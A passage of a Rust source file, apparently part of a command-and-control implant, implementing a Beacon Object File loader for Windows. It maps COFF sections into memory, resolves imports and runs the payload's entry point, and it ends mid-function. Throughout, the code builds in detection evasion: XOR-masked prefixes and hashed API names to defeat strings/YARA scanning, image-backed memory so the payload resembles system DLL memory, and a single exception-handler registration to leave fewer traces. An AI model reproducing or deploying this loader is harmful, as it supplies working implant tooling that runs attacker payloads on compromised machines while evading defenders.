//! COFF/BOF (Beacon Object File) loader for inline execution.
//!
//! On Windows this module parses a COFF object file, maps its sections into
//! executable memory, resolves external imports (Beacon API functions and
//! dynamic DLL exports), applies relocations, and invokes the designated
//! entry point.
//!
//! On non-Windows targets the loader returns an error immediately — BOF
//! execution is only meaningful on a Windows host.

use std::sync::atomic::AtomicBool;
use std::sync::{Arc, Mutex};

use red_cell_common::transport::kcp::KcpSession;
use tracing::warn;

#[cfg(windows)]
use crate::beacon_api::{hash_symbol_name, resolve_beacon_api};
#[cfg(windows)]
use crate::bof_context::BOF_OUTPUT_TLS;

// Re-export all public types so existing callers need no changes.
pub use crate::bof_context::{
    BOF_CALLBACK_CHUNK, BOF_CALLBACK_ERROR, BOF_CALLBACK_OUTPUT, BOF_COULD_NOT_RUN, BOF_EXCEPTION,
    BOF_RAN_OK, BOF_SYMBOL_NOT_FOUND, BofCallback, BofChunkSink, BofContext, BofOutputQueue,
    BofResult, DataParser, bof_stop_requested, clear_bof_chunk_sink, clear_bof_context,
    clear_bof_stop_flag, new_bof_output_queue, set_bof_chunk_sink, set_bof_context,
    set_bof_stop_flag,
};

#[cfg(windows)]
#[path = "coffeeldr_plan.rs"]
mod bof_plan;

// ─── Win32 export resolution cache (Windows) ──────────────────────────────
//
// BOF 同一份目标文件会被反复执行（内置截图/文件/进程类命令每次请求都会走一遍
// 加载器）。外部符号解析原本每次都要重新做 GetModuleHandleA / LoadLibraryA /
// GetProcAddress，且为每个符号分配 C 字符串；这里做进程级缓存，正结果复用、
// 缺失结果不缓存（允许后续 DLL 加载后再解析）。

/// 进程级 Win32 导出地址缓存：key 为符号类别 + 名称，value 为解析出的函数地址。
#[cfg(windows)]
fn win32_export_cache() -> &'static Mutex<std::collections::HashMap<String, u64>> {
    static CACHE: std::sync::OnceLock<Mutex<std::collections::HashMap<String, u64>>> =
        std::sync::OnceLock::new();
    CACHE.get_or_init(|| Mutex::new(std::collections::HashMap::new()))
}

/// 先查缓存；未命中时执行 `resolve` 并缓存正结果。
#[cfg(windows)]
fn resolve_win32_export_cached<F>(key: String, resolve: F) -> Option<u64>
where
    F: FnOnce() -> Option<u64>,
{
    if let Ok(cache) = win32_export_cache().lock()
        && let Some(&addr) = cache.get(&key)
    {
        return Some(addr);
    }
    let addr = resolve()?;
    if let Ok(mut cache) = win32_export_cache().lock() {
        cache.insert(key, addr);
    }
    Some(addr)
}

#[cfg(all(test, windows))]
thread_local! {
    /// 测试专用：让下一次 BOF 装载直接使用一个已有的 image-backed 基址。
    static MODULE_BACKED_BOF_IMAGE: std::cell::Cell<*mut u8> =
        const { std::cell::Cell::new(std::ptr::null_mut()) };
    /// 测试专用：强制跳过 image-backed 分配，验证段映射回退。
    static FORCE_SECTION_VIEW: std::cell::Cell<bool> = const { std::cell::Cell::new(false) };
}

#[cfg(all(test, windows))]
fn with_module_backed_bof_image<R>(base: *mut u8, run: impl FnOnce() -> R) -> R {
    struct Reset;

    impl Drop for Reset {
        fn drop(&mut self) {
            MODULE_BACKED_BOF_IMAGE.with(|cell| cell.set(std::ptr::null_mut()));
        }
    }

    MODULE_BACKED_BOF_IMAGE.with(|cell| cell.set(base));
    let _reset = Reset;
    run()
}

#[cfg(all(test, windows))]
fn with_forced_section_view<R>(run: impl FnOnce() -> R) -> R {
    struct Reset;

    impl Drop for Reset {
        fn drop(&mut self) {
            FORCE_SECTION_VIEW.with(|cell| cell.set(false));
        }
    }

    FORCE_SECTION_VIEW.with(|cell| cell.set(true));
    let _reset = Reset;
    run()
}

#[cfg(all(test, windows))]
#[allow(unsafe_code)]
fn module_image_size(base: *mut u8) -> Option<usize> {
    use windows_sys::Win32::System::Diagnostics::Debug::IMAGE_NT_HEADERS64;
    use windows_sys::Win32::System::SystemServices::IMAGE_DOS_HEADER;

    const IMAGE_DOS_SIGNATURE: u16 = 0x5A4D;
    const IMAGE_NT_SIGNATURE: u32 = 0x0000_4550;

    // SAFETY: base 来自成功加载的模块；仅在测试 spike 中读取 PE 头。
    unsafe {
        let dos = base.cast::<IMAGE_DOS_HEADER>();
        if (*dos).e_magic != IMAGE_DOS_SIGNATURE {
            return None;
        }
        let nt = base.add((*dos).e_lfanew as usize).cast::<IMAGE_NT_HEADERS64>();
        if (*nt).Signature != IMAGE_NT_SIGNATURE {
            return None;
        }
        Some((*nt).OptionalHeader.SizeOfImage as usize)
    }
}

/// BOF 装载器使用的映像内存。
///
/// 优先用系统 DLL 的 image-backed 视图（`MEM_IMAGE`），其次用分页文件后备的
/// 段映射（`MEM_MAPPED`），再失败回落私有 RW 内存，保证功能不因环境限制而中断。
#[cfg(windows)]
enum BofImageMemory {
    /// 来自系统 DLL 文件、由本进程自己创建/释放的 image-backed 视图。
    ImageBacked(crate::nativecall::ImageSectionView),
    /// `NtCreateSection` + `NtMapViewOfSection` 的映射视图，Drop 时解除映射。
    Mapped(crate::nativecall::SectionView),
    /// `NtAllocateVirtualMemory` 回退的私有内存（`MEM_PRIVATE`），Drop 时释放。
    Private(*mut u8),
    /// 测试 spike：借用已加载的 `MEM_IMAGE` 模块区域，不负责释放。
    #[cfg(test)]
    Module(*mut u8),
}

#[cfg(windows)]
impl BofImageMemory {
    /// 分配 `len` 字节 RW 内存。
    ///
    /// `profile` 来自 `SpecterConfig.memory_alloc`：
    /// `0` = 默认 image-backed → 段映射 → 私有；`1` = 强制段映射 → 私有；
    /// `2` = 强制私有内存；其它值按默认处理。
    fn alloc(len: usize, profile: u32) -> Option<Self> {
        const ALLOC_DEFAULT: u32 = 0;
        const ALLOC_PRIVATE: u32 = 2;

        #[cfg(test)]
        if let Some(base) = MODULE_BACKED_BOF_IMAGE.with(|cell| {
            let base = cell.get();
            (!base.is_null()).then_some(base)
        }) {
            return match module_image_size(base) {
                Some(size) if len <= size => {
                    let maybe_old = crate::nativecall::virtual_protect(
                        base.cast(),
                        len,
                        windows_sys::Win32::System::Memory::PAGE_READWRITE,
                    );
                    if maybe_old.is_none() {
                        warn!(len, "BOF: failed to make module-backed test image writable");
                        return None;
                    }
                    Some(Self::Module(base))
                }
                _ => {
                    warn!(len, "BOF: module-backed test image is too small");
                    None
                }
            };
        }
        #[cfg(test)]
        let force_section = FORCE_SECTION_VIEW.with(|cell| cell.get());
        #[cfg(not(test))]
        let force_section = false;
        if profile == ALLOC_DEFAULT
            && !force_section
            && let Some(view) = crate::nativecall::ImageSectionView::alloc(len)
        {
            let base = view.base() as usize;
            let mut writable = true;
            let mut offset = 0usize;
            while offset < len {
                // SEC_IMAGE 的节保护按页/节生效，逐页改成 RW 比一整段保护更可靠。
                let page_ptr = (base + offset) as *mut core::ffi::c_void;
                if crate::nativecall::virtual_protect(
                    page_ptr,
                    (len - offset).min(0x1000),
                    windows_sys::Win32::System::Memory::PAGE_READWRITE,
                )
                .is_none()
                {
                    writable = false;
                    break;
                }
                offset += 0x1000;
            }
            if writable {
                return Some(Self::ImageBacked(view));
            }
            drop(view);
            warn!(len, "BOF: image-backed section not writable; falling back to section view");
        }
        if profile != ALLOC_PRIVATE
            && let Some(view) = crate::nativecall::SectionView::alloc(len, std::ptr::null())
        {
            return Some(Self::Mapped(view));
        }
        warn!(len, "BOF: section mapping failed; falling back to private RW allocation");
        // SAFETY: 只申请可读写内存；失败返回空指针由调用方处理。
        let pointer = crate::nativecall::virtual_alloc(
            len,
            windows_sys::Win32::System::Memory::PAGE_READWRITE,
        ) as *mut u8;
        if pointer.is_null() { None } else { Some(Self::Private(pointer)) }
    }

    /// 区域基址。
    fn base(&self) -> *mut u8 {
        match self {
            Self::ImageBacked(view) => view.base() as *mut u8,
            Self::Mapped(view) => view.base() as *mut u8,
            Self::Private(pointer) => *pointer,
            #[cfg(test)]
            Self::Module(pointer) => *pointer,
        }
    }
}

#[cfg(windows)]
impl Drop for BofImageMemory {
    fn drop(&mut self) {
        if let Self::Private(pointer) = self {
            crate::nativecall::virtual_free((*pointer).cast());
        }
    }
}

/// 兼容 API 命名段识别。
///
/// 前缀常量用 XOR 掩码存放，避免在产物里留下可被 strings/YARA 直接命中的
/// 明文标记；运行时还原后按字节比较。已知的完整 API 名走
/// [`resolve_beacon_api`] 的哈希表，这里只兜底识别“未实现但同属命名段”的
/// 符号（它们和以前一样解析为空槽，而不是判成符号缺失）。
#[cfg(windows)]
fn is_compat_api_symbol(sym_name: &str) -> bool {
    /// 前缀掩码。
    const PREFIX_MASK: u8 = 0x5A;
    /// `"Beacon"` 逐字节 XOR 0x5A 后的结果。
    const MASKED_BEACON: [u8; 6] = [0x18, 0x3F, 0x3B, 0x39, 0x35, 0x34];
    /// `"Sl"` 逐字节 XOR 0x5A 后的结果。
    const MASKED_SL: [u8; 2] = [0x09, 0x36];

    let Some(bare) = sym_name.strip_prefix("__imp_") else {
        return false;
    };
    let bytes = bare.as_bytes();
    let starts_with_masked = |masked: &[u8]| -> bool {
        bytes.len() >= masked.len()
            && bytes.iter().zip(masked).take(masked.len()).all(|(b, m)| *b ^ PREFIX_MASK == *m)
    };
    starts_with_masked(&MASKED_BEACON) || starts_with_masked(&MASKED_SL)
}

// ─── VEH for BOF crash diagnostics (Windows) ──────────────────────────────
//
// Rust's catch_unwind CANNOT catch Windows hardware exceptions (access
// violations, etc.) on the gnu target.  A Vectored Exception Handler fires
// before the process terminates, giving us the exception code, faulting
// address, and (for AVs) the read/write/execute flag and target address.
//
// The handler stores details in atomics (safe inside an exception handler —
// no locks) and writes directly to stderr (no tracing mutex reentrancy risk).
// It returns EXCEPTION_CONTINUE_EXECUTION to suppress the exception so the
// process survives — critical for batch BOF testing where one crashing BOF
// must not kill the agent.

#[cfg(windows)]
#[allow(unsafe_code)]
mod crash_veh {
    use std::sync::Once;
    use std::sync::atomic::{AtomicBool, AtomicI32, AtomicU64, Ordering};

    pub(crate) static EXCEPTION_CODE: AtomicI32 = AtomicI32::new(0);
    pub(crate) static EXCEPTION_ADDR: AtomicU64 = AtomicU64::new(0);
    // For access violations: ExceptionInformation[0] = op, [1] = faulting VA
    pub(crate) static EXCEPTION_OP: AtomicU64 = AtomicU64::new(u64::MAX);
    pub(crate) static EXCEPTION_FAULT_VA: AtomicU64 = AtomicU64::new(0);
    /// 同一次 BOF 执行里已经「吞掉」的访问违例次数。
    ///
    /// 加载器靠「把 RIP +1 再继续执行」避免死循环，但这招只对读/写空指针
    /// 有效：一旦执行流跳进不可执行页（典型是重定位把未解析的外部符号补成 0），
    /// 每 +1 字节都会再触发一次同类异常，形成每 CPU 周期一次的无限刷屏。
    /// 超过上限就放行异常，让线程按正常未处理异常终止——测试里立刻看到失败，
    /// 而不是整个进程卡死。
    pub(crate) static FAULT_COUNT: AtomicU64 = AtomicU64::new(0);
    /// 是否处于 BOF 执行窗口。VEH 常驻进程，但只有窗口内的访问违例才会被吞掉；
    /// 其它时间（包括其它线程）一律放行，交回系统处理。
    static ACTIVE: AtomicBool = AtomicBool::new(false);
    /// 单次 BOF 执行最多吞掉的访问违例次数（首次真实崩溃 + 少量连锁）。
    const MAX_HANDLED_FAULTS: u64 = 64;

    /// 进程生命周期内只注册一次 VEH。
    ///
    /// 之前每次 BOF 执行都 `AddVectoredExceptionHandler` + 反注册一对，
    /// 既产生重复的注册调用痕迹，也让异常分发链每次都在抖动。改为启动时
    /// 首次执行时注册一次、永不反注册；是否处理仍由 [`begin`]/[`end`] 窗口控制。
    pub(crate) fn begin() {
        static INSTALL: Once = Once::new();
        INSTALL.call_once(|| {
            // SAFETY: handler 是 'static 的 extern "system" 函数；注册一次常驻，
            // 返回值只用于注册/移除配对，无需保存。
            unsafe {
                windows_sys::Win32::System::Diagnostics::Debug::AddVectoredExceptionHandler(
                    1,
                    Some(handler),
                );
            }
        });
        reset();
        ACTIVE.store(true, Ordering::SeqCst);
    }

    /// 结束本次 BOF 执行窗口；之后发生的访问违例不再被本 handler 吞掉。
    pub(crate) fn end() {
        ACTIVE.store(false, Ordering::SeqCst);
    }

    /// Clear globals before each BOF execution.
    pub(crate) fn reset() {
        EXCEPTION_CODE.store(0, Ordering::SeqCst);
        EXCEPTION_ADDR.store(0, Ordering::SeqCst);
        EXCEPTION_OP.store(u64::MAX, Ordering::SeqCst);
        EXCEPTION_FAULT_VA.store(0, Ordering::SeqCst);
        FAULT_COUNT.store(0, Ordering::SeqCst);
    }

    /// True if the VEH recorded an exception during the last execution.
    pub(crate) fn occurred() -> bool {
        EXCEPTION_CODE.load(Ordering::SeqCst) != 0
    }

    pub(crate) unsafe extern "system" fn handler(
        exception_info: *mut windows_sys::Win32::System::Diagnostics::Debug::EXCEPTION_POINTERS,
    ) -> i32 {
        if !ACTIVE.load(Ordering::SeqCst) {
            return 0; // EXCEPTION_CONTINUE_SEARCH
        }
        if exception_info.is_null() {
            return 0; // EXCEPTION_CONTINUE_SEARCH
        }
        let ep = unsafe { &mut *exception_info };
        if ep.ExceptionRecord.is_null() {
            return 0;
        }
        let rec = unsafe { &*ep.ExceptionRecord };
        let code = rec.ExceptionCode;
        let addr = rec.ExceptionAddress as u64;

        EXCEPTION_CODE.store(code, Ordering::SeqCst);
        EXCEPTION_ADDR.store(addr, Ordering::SeqCst);

        let code_u = code as u32;
        if code_u == 0xC0000005 && rec.NumberParameters >= 2 {
            let op = rec.ExceptionInformation[0] as u64;
            let fa = rec.ExceptionInformation[1] as u64;
            EXCEPTION_OP.store(op, Ordering::SeqCst);
            EXCEPTION_FAULT_VA.store(fa, Ordering::SeqCst);
        }

        let fault_no = FAULT_COUNT.fetch_add(1, Ordering::SeqCst) + 1;
        if fault_no > MAX_HANDLED_FAULTS {
            // 已经在坏地址上连锁炸穿上限：不再吞异常，交回系统按正常崩溃处理。
            return 0; // EXCEPTION_CONTINUE_SEARCH
        }

        // Only handle ACCESS_VIOLATION (0xC0000005). For all other exceptions,
        // return CONTINUE_SEARCH.
        if code_u != 0xC0000005 {
            return 0; // EXCEPTION_CONTINUE_SEARCH
        }

        // Suppress the AV and skip the faulting instruction to prevent an
        // infinite loop (CONTINUE_EXECUTION alone re-runs the faulting
        // instruction, which triggers the same AV again). We advance RIP by
        // a conservative amount (1 byte for most x86 instructions is wrong,
        // but for NULL-read crashes the BOF code is already in an undefined
        // state — the goal is just to break out of the loop and let the BOF
        // function return with garbage, keeping the agent alive).
        if !ep.ContextRecord.is_null() {
            let ctx = unsafe { &mut *ep.ContextRecord };
            // For NULL-target reads/writes, set the destination register to
            // 0 (NULL) and advance RIP by a small amount. This is a
            // best-effort recovery — the BOF's logic may be corrupted, but
            // the process will survive and eventually return from the BOF.
            // Skip 1 byte — just enough to avoid re-executing the exact
            // same instruction. The x86 decoder will find the next
            // instruction boundary eventually.
            ctx.Rax = 0; // Clear RAX (common return value register)
            ctx.Rip = ctx.Rip.wrapping_add(1); // Skip 1 byte
        }

        -1 // EXCEPTION_CONTINUE_EXECUTION
    }
}

// ─── Windows implementation ─────────────────────────────────────────────────

/// Execute a BOF (COFF object file) with the given entry function and arguments.
///
/// # Arguments
///
/// * `function_name` — Exported function to call (e.g. `"go"`).
/// * `object_data` — Raw COFF object file bytes.
/// * `arg_data` — Packed argument buffer for the BOF.
/// * `_threaded` — Whether to run in a dedicated thread (currently ignored;
///   all executions are synchronous).
///
/// Returns a [`BofResult`] containing one or more callbacks describing the
/// outcome.
#[cfg(windows)]
#[allow(unsafe_code)]
pub fn coffee_execute(
    function_name: &str,
    object_data: &[u8],
    arg_data: &[u8],
    _threaded: bool,
) -> BofResult {
    coffee_execute_with_profile(
        function_name,
        object_data,
        arg_data,
        _threaded,
        crate::config::SpecterConfig::default().memory_alloc,
    )
}

/// 带 OPSEC profile 执行 BOF；`memory_alloc` 对应 `SpecterConfig.memory_alloc`。
#[cfg(windows)]
#[allow(unsafe_code)]
pub fn coffee_execute_with_profile(
    function_name: &str,
    object_data: &[u8],
    arg_data: &[u8],
    _threaded: bool,
    memory_alloc: u32,
) -> BofResult {
    use std::collections::HashMap;

    // ── COFF 常量 ───────────────────────────────────────────────────────

    const IMAGE_REL_AMD64_ADDR64: u16 = 1;
    const IMAGE_REL_AMD64_ADDR32NB: u16 = 3;
    const IMAGE_REL_AMD64_REL32: u16 = 4;

    const IMAGE_SCN_CNT_CODE: u32 = 0x0000_0020;
    const IMAGE_SCN_MEM_EXECUTE: u32 = 0x2000_0000;
    const IMAGE_SCN_MEM_WRITE: u32 = 0x8000_0000;

    /// Read a little-endian i32 from mapped section memory (for relocation addends).
    unsafe fn ptr_read_i32(addr: *mut u8) -> i32 {
        unsafe { i32::from_le_bytes([*addr, *addr.add(1), *addr.add(2), *addr.add(3)]) }
    }

    // 阶段计时起点：包含元数据计划加载/缓存查找、节映像分配与导入解析。
    let started = std::time::Instant::now();
    let Some(plan) = bof_plan::load(object_data, function_name) else {
        return BofResult {
            callbacks: vec![BofCallback {
                callback_type: BOF_COULD_NOT_RUN,
                payload: Vec::new(),
                request_id: 0,
            }],
        };
    };

    // ── Allocate memory for sections ────────────────────────────────────

    // 所有节合并到一块连续区域：节间按 4KB 页对齐。近地址 arena 紧随其后放在
    // 同一映射视图里，跳板与指针槽天然在 ±2GB 内，不再需要单独的可执行私页。
    let mut total_section_bytes: usize = 0;
    for sec in &plan.sections {
        let Some(total) = total_section_bytes.checked_add(sec.aligned_size) else {
            return BofResult {
                callbacks: vec![BofCallback {
                    callback_type: BOF_COULD_NOT_RUN,
                    payload: Vec::new(),
                    request_id: 0,
                }],
            };
        };
        total_section_bytes = total;
    }

    /// 每个外部符号在 arena 里最多占一个 16 字节槽（8B 指针槽或 14B 跳板对齐）。
    const NEAR_SLOT_BYTES: usize = 16;
    /// 页大小：arena 长度向上取整到整页，保证映射视图边界清晰。
    const ARENA_PAGE_BYTES: usize = 4096;
    let near_slots_bytes = match plan
        .external_symbols
        .len()
        .checked_add(1)
        .and_then(|count| count.checked_mul(NEAR_SLOT_BYTES))
    {
        Some(bytes) => bytes,
        None => {
            return BofResult {
                callbacks: vec![BofCallback {
                    callback_type: BOF_COULD_NOT_RUN,
                    payload: Vec::new(),
                    request_id: 0,
                }],
            };
        }
    };
    let near_arena_bytes = (near_slots_bytes + ARENA_PAGE_BYTES - 1) & !(ARENA_PAGE_BYTES - 1);
    let view_len = match total_section_bytes.checked_add(near_arena_bytes) {
        Some(len) => len,
        None => {
            return BofResult {
                callbacks: vec![BofCallback {
                    callback_type: BOF_COULD_NOT_RUN,
                    payload: Vec::new(),
                    request_id: 0,
                }],
            };
        }
    };

    // 全空节时不分配，返回空指针由后续逻辑按零基址处理。
    let bof_memory: Option<BofImageMemory> = if total_section_bytes == 0 {
        None
    } else {
        match BofImageMemory::alloc(view_len, memory_alloc) {
            Some(memory) => Some(memory),
            None => {
                return BofResult {
                    callbacks: vec![BofCallback {
                        callback_type: BOF_COULD_NOT_RUN,
                        payload: Vec::new(),
                        request_id: 0,
                    }],
                };
            }
        }
    };
    let section_region: *mut u8 =
        bof_memory.as_ref().map_or(std::ptr::null_mut(), BofImageMemory::base);
    if total_section_bytes > 0 && section_region.is_null() {
        return BofResult {
            callbacks: vec![BofCallback {
                callback_type: BOF_COULD_NOT_RUN,
                payload: Vec::new(),
                request_id: 0,
            }],
        };
    }
    // 近地址 arena 与节映像同属一块视图（或回退时的同一私有分配）。
    let near_arena: *mut u8 = if bof_memory.is_some() {
        // SAFETY: view_len 已按 total_section_bytes + near_arena_bytes 校验。
        unsafe { section_region.add(total_section_bytes) }
    } else {
        std::ptr::null_mut()
    };
    let near_arena_len = if bof_memory.is_some() { near_arena_bytes } else { 0 };
    let mut near_cursor: usize = 0;

    let mut section_bases: Vec<*mut u8> = Vec::with_capacity(plan.sections.len());
    let mut section_offset: usize = 0;
    for sec in &plan.sections {
        if sec.aligned_size == 0 {
            section_bases.push(std::ptr::null_mut());
            continue;
        }

        // SAFETY: section_offset 按 aligned_size 逐个累加，始终小于
        // total_section_bytes；section_region 非空且按页对齐。
        let base = unsafe { section_region.add(section_offset) };
        section_offset += sec.aligned_size;

        // Copy section data
        if sec.size_of_raw_data > 0 && sec.pointer_to_raw_data > 0 {
            let src_start = sec.pointer_to_raw_data as usize;
            if let Some(src_end) = src_start.checked_add(sec.size_of_raw_data as usize)
                && src_end <= object_data.len()
            {
                unsafe {
                    std::ptr::copy_nonoverlapping(
                        object_data[src_start..src_end].as_ptr(),
                        base,
                        sec.size_of_raw_data as usize,
                    );
                }
            }
        }

        section_bases.push(base);
    }

    // COFF 没有 PE 头里的 ImageBase 字段：整个 BOF 的「映像」就是这里分配的一组节。
    // 取所有非空节基址的最小值当 __ImageBase —— ADDR32NB（image-relative）重定位与
    // .pdata/.xdata 的 unwind 描述表都以它为原点。
    let image_base: u64 =
        section_bases.iter().filter(|b| !b.is_null()).map(|&b| b as u64).min().unwrap_or(0);

    // 入口点地址依赖本次分配的节基址；计划里只缓存 (节下标, 节内偏移)。
    let entry_point: Option<*const u8> = plan.entry_point.and_then(|(sec_idx, value)| {
        section_bases
            .get(sec_idx)
            .filter(|base| !base.is_null())
            .map(|&base| (base as u64 + u64::from(value)) as *const u8)
    });
    let symbols_done = started.elapsed();

    // ── Resolve external imports ────────────────────────────────────────

    let external_symbols = &plan.external_symbols;
    tracing::info!(external_count = external_symbols.len(), "BOF: resolving external imports");
    // Log resolved/missing counts after the loop below.
    // BOF output buffer — Beacon API callbacks (BeaconPrintf / BeaconOutput)
    // append to this Vec through the thread-local `BOF_OUTPUT_TLS`.
    let mut bof_output: Vec<u8> = Vec::new();
    let bof_arg_data: *const u8 = arg_data.as_ptr();
    let bof_arg_len: u32 = arg_data.len() as u32;

    // ── 近地址 arena：跳出 rel32 可达范围的两类重定位目标 ──────────────
    //
    // 有两类目标必须落在「调用点 ±2GB」内，否则 32 位位移被截断成垃圾页：
    //   1. `call rel32` 直呼的运行时辅助函数（`__chkstk` / `memcpy`）——用跳板；
    //   2. `call [rip+disp32]` 读的函数指针槽（`__imp_*`）——槽本身。
    // ntdll 地址在 0x7FFE…，系统堆地址也不受控，所以两者都放在紧邻 BOF 节的
    // 同一个映射视图尾部（近地址 arena）。
    // 这正是本文件 fs BOF 曾炸在 `0x2380_093A6280` 的根因：`__chkstk` 被直接
    // 重定位到 ntdll，call rel32 截断后跳进非映像页。
    /// 单条跳板长度：`jmp qword ptr [rip+0]`(6B) + 目标地址(8B)。
    const THUNK_SIZE: usize = 14;

    /// 在近地址 arena 内顺序切一块 16 字节对齐的空间；空间不足返回 None，
    /// 调用方按 missing symbol 处理。arena 与节映像同属一块视图，天然可达。
    fn near_alloc(
        arena: *mut u8,
        arena_len: usize,
        cursor: &mut usize,
        size: usize,
    ) -> Option<u64> {
        const SLOT_ALIGN: usize = 16;
        let need = (size + SLOT_ALIGN - 1) & !(SLOT_ALIGN - 1);
        if arena.is_null() || need > arena_len {
            return None;
        }
        let used = *cursor;
        let end = used.checked_add(need)?;
        if end > arena_len {
            return None;
        }
        let addr = arena as u64 + used as u64;
        *cursor = end;
        Some(addr)
    }

    /// 写一条跳板：`jmp qword ptr [rip+0]` + 8 字节目标地址。
    ///
    /// 只改 RIP，不碰通用寄存器和栈；`call` 的返回地址仍留在调用方栈上，
    /// 因此对 `__chkstk`（RAX 传帧大小）与 `memcpy`（RAX 返回目标）都等价直呼。
    fn write_thunk(addr: u64, target: u64) {
        const JMP_QWORD_PTR_RIP: [u8; 6] = [0xFF, 0x25, 0x00, 0x00, 0x00, 0x00];
        // SAFETY: addr 来自 near_alloc，按 16 字节切槽，14 字节必在页内。
        unsafe {
            let dst = addr as usize as *mut u8;
            std::ptr::copy_nonoverlapping(JMP_QWORD_PTR_RIP.as_ptr(), dst, 6);
            std::ptr::copy_nonoverlapping(target.to_le_bytes().as_ptr(), dst.add(6), 8);
        }
    }

    /// 在近地址 arena 写一个指针槽（`call [rip+disp32]` 的落点），返回槽地址。
    fn put_slot(arena: *mut u8, arena_len: usize, cursor: &mut usize, value: u64) -> Option<u64> {
        let addr = near_alloc(arena, arena_len, cursor, 8)?;
        // SAFETY: addr 是刚切出的 8 字节槽，未与其他分配重叠。
        unsafe {
            std::ptr::copy_nonoverlapping(
                value.to_le_bytes().as_ptr(),
                addr as usize as *mut u8,
                8,
            );
        }
        Some(addr)
    }

    let mut resolved_imports: HashMap<usize, u64> = HashMap::new();
    let mut missing_symbols: Vec<String> = Vec::new();

    /// 解析「直接调用」形态的外部符号。
    ///
    /// COFF 里带 `__imp_` 前缀的符号由代码用 `call [rip+disp32]` 读函数指针槽，
    /// 要重定位到槽地址；而不带前缀的外部符号（`__chkstk`、`memcpy` 一类）是
    /// 编译器直接 `call rel32`，必须重定位到函数真实地址。MSVC 不开 CRT 时这两类
    /// 会混在同一个目标文件里，漏掉后者就会把 call 补成 0 地址（本项目的 fs BOF
    /// 就是这么崩的）。ntdll 已导出这几个运行时辅助实现，直接取来用。
    fn resolve_direct_runtime_symbol(name: &str) -> Option<u64> {
        // 白名单只放行语义明确的「裸函数符号」：未知的裸外部数据符号
        // （例如 /GS 的 __security_cookie）必须走 missing symbol，不能猜。
        //
        // ToolHelp 一族必须在这里：`TlHelp32.h` 的声明没有 `WINBASEAPI`，
        // 编译出来是裸外部符号而不是 `__imp_` 导入槽，漏掉会让 proc BOF 在
        // 导入解析阶段直接 missing symbol，整条命令静默回落原生实现。
        // 名字字面量只用编译期哈希参与比较，不在产物里留下可直接匹配的函数名。
        const DIRECT_BARE_HASHES: [u64; 14] = [
            // 编译器运行时辅助（MSVC 不开 CRT 时直接 call rel32）。
            hash_symbol_name(b"__chkstk"),
            hash_symbol_name(b"_chkstk"),
            hash_symbol_name(b"memcpy"),
            hash_symbol_name(b"memset"),
            hash_symbol_name(b"memmove"),
            hash_symbol_name(b"strlen"),
            // TlHelp32.h 的进程/模块/线程/堆快照函数（kernel32 导出）。
            hash_symbol_name(b"CreateToolhelp32Snapshot"),
            hash_symbol_name(b"Process32FirstW"),
            hash_symbol_name(b"Process32NextW"),
            hash_symbol_name(b"Module32FirstW"),
            hash_symbol_name(b"Module32NextW"),
            hash_symbol_name(b"Thread32First"),
            hash_symbol_name(b"Thread32Next"),
            hash_symbol_name(b"Heap32ListFirst"),
        ];
        if !DIRECT_BARE_HASHES.contains(&hash_symbol_name(name.as_bytes())) {
            return None;
        }
        let key = format!("bare:{name}");
        resolve_win32_export_cached(key, || {
            for dll in ["ntdll.dll\0", "kernel32.dll\0"] {
                let module = crate::dynapi::get_module_handle_a(dll.as_ptr());
                if module.is_null() {
                    continue;
                }
                let func_cstr = format!("{name}\0");
                let proc = crate::dynapi::get_proc_address(module, func_cstr.as_ptr());
                if let Some(addr) = proc {
                    return Some(addr as usize as u64);
                }
            }
            None
        })
    }

    for (&sym_idx_key, sym_name) in external_symbols {
        // MSVC 2022+ 会把 __ImageBase 写成外部符号：.pdata/.xdata 的 unwind
        // 描述表、以及访问全局变量时用的 image-relative 寻址都会引用它。
        // 它不是导入函数，不该进函数指针槽，直接解析成上面算出的映像起点。
        if sym_name == "__ImageBase" {
            resolved_imports.insert(sym_idx_key, image_base);
            continue;
        }

        // 已知的 Beacon 兼容 API 与本项目桥接导出：按哈希查表，产物里没有明文名。
        if let Some(func_addr) = resolve_beacon_api(sym_name) {
            match put_slot(near_arena, near_arena_len, &mut near_cursor, func_addr) {
                Some(slot_addr) => {
                    resolved_imports.insert(sym_idx_key, slot_addr);
                }
                None => missing_symbols.push(sym_name.clone()),
            }
        } else if is_compat_api_symbol(sym_name) {
            // 未实现的兼容 API：解析为空槽（与原行为一致），不把整支 BOF 判成
            // 符号缺失；调用进空地址时由执行期异常兜底。
            warn!(symbol = %sym_name, "BOF: unresolved compatibility API, using null slot");
            match put_slot(near_arena, near_arena_len, &mut near_cursor, 0) {
                Some(slot_addr) => {
                    resolved_imports.insert(sym_idx_key, slot_addr);
                }
                None => missing_symbols.push(sym_name.clone()),
            }
        } else if let Some(import_name) = sym_name.strip_prefix("__imp_") {
            // strip __imp_
            if let Some(dollar_pos) = import_name.find('$') {
                let dll_name = &import_name[..dollar_pos];
                let func_name = &import_name[dollar_pos + 1..];

                let key = format!("dll:{dll_name}!{func_name}");
                let resolved = resolve_win32_export_cached(key, || {
                    let dll_cstr = format!("{dll_name}\0");
                    let module = crate::dynapi::load_library_a(dll_cstr.as_ptr());
                    if module.is_null() {
                        return None;
                    }
                    let func_cstr = format!("{func_name}\0");
                    let proc = crate::dynapi::get_proc_address(module, func_cstr.as_ptr());
                    proc.map(|addr| addr as usize as u64)
                });
                if let Some(addr) = resolved {
                    match put_slot(near_arena, near_arena_len, &mut near_cursor, addr) {
                        Some(slot_addr) => {
                            resolved_imports.insert(sym_idx_key, slot_addr);
                        }
                        None => missing_symbols.push(format!("{dll_name}!{func_name}")),
                    }
                } else {
                    missing_symbols.push(format!("{dll_name}!{func_name}"));
                }
            } else {
                // 依次在 ntdll / kernel32 / gdi32 / user32 里按名字查。
                // user32 必须带上：剪贴板（OpenClipboard / GetClipboardData）、窗口、输入类 BOF
                // 都直接 __declspec(dllimport) 了 user32 的导出，漏掉它会让这些 BOF 在
                // 解析导入阶段就以 missing_symbols 失败。
                // gdi32 必须带上：截图 BOF 用 GetDC / CreateDIBSection / BitBlt / SelectObject，
                // 这些导出只在 gdi32，漏掉它截图 BOF 一样在解析阶段就 missing_symbols。
                let key = format!("search:{import_name}");
                let resolved = resolve_win32_export_cached(key, || {
                    for dll in &["ntdll.dll\0", "kernel32.dll\0", "gdi32.dll\0", "user32.dll\0"] {
                        let module = crate::dynapi::get_module_handle_a(dll.as_ptr());
                        if module.is_null() {
                            continue;
                        }
                        let func_cstr = format!("{import_name}\0");
                        let proc = crate::dynapi::get_proc_address(module, func_cstr.as_ptr());
                        if let Some(addr) = proc {
                            return Some(addr as usize as u64);
                        }
                    }
                    None
                });
                if let Some(addr) = resolved {
